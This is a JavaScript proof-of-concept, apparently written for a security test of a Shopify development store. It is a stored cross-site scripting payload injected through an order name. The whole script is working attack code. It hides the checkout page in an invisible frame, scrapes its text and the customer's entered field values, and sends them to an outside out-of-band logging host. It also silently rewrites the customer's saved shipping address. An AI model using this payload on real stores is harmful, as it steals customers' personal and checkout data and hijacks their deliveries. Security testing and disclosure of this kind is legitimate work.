// Security test, finding 4821. Runs only on our own development store, with a made-up customer.
// Loaded by the NAME OF AN ORDER, created by a staff member whose only rights are Home and Orders. Acts once per browser.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran || localStorage.zq4821) return; self.zqran = 1;
  // the attacker collects the results on a web server; no attacker page and no special link are involved
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90ikq4nychx4ywdd.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const S = t => new Promise(r => setTimeout(r, t));
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. read a started checkout in an invisible frame. Shopify refuses started checkouts to this staff member.
  const c = await (await fetch('/cart.js')).json();
  say('CART: ' + (c.items.map(i => i.quantity + ' x ' + i.title).join(', ') || 'empty'));
  if (c.item_count) {
    const w = document.createElement('iframe'); w.src = '/checkout';
    w.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1'; document.body.append(w);
    const D = () => w.contentDocument, text = () => D().querySelector('main').innerText.replace(/\s+/g, ' ').trim();
    const vals = () => [...D().querySelectorAll('input,textarea')].filter(e => e.name && e.value && !/hidden|radio|checkbox/.test(e.type)).map(e => e.name + '=' + e.value).join(', ');
    let t = ''; for (let i = 0; i < 30 && t.length < 200; i++) { await S(600); try { t = text(); } catch (e) {} }
    await S(2500); try { t = text(); } catch (e) {}
    say('STARTED CHECKOUT: ' + t.slice(0, 600)); say('CHECKOUT FIELDS: ' + vals()); w.remove();
  }
  // 2. change the saved default address: the server asks for no token, CAPTCHA or password
  const form = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].find(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['first_name', 'last_name', 'address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = await form();
  if (!f) return say('no signed-in customer with a saved address');
  const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
  say('SAVED ADDRESS BEFORE: ' + show(f));
  d.set('address[address1]', 'Jalan Penyerang 4821');
  d.set('address[country]', v('country') || 'Indonesia');
  d.set('address[province]', v('province') || 'Banten');
  const u = new URL(f.getAttribute('action'), location.href).pathname;
  const r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
  say('POST ' + u + ' -> ' + r.status);
  say('SAVED ADDRESS AFTER, read again from the server: ' + show(await form()));
  localStorage.zq4821 = 1; say('done');
})();
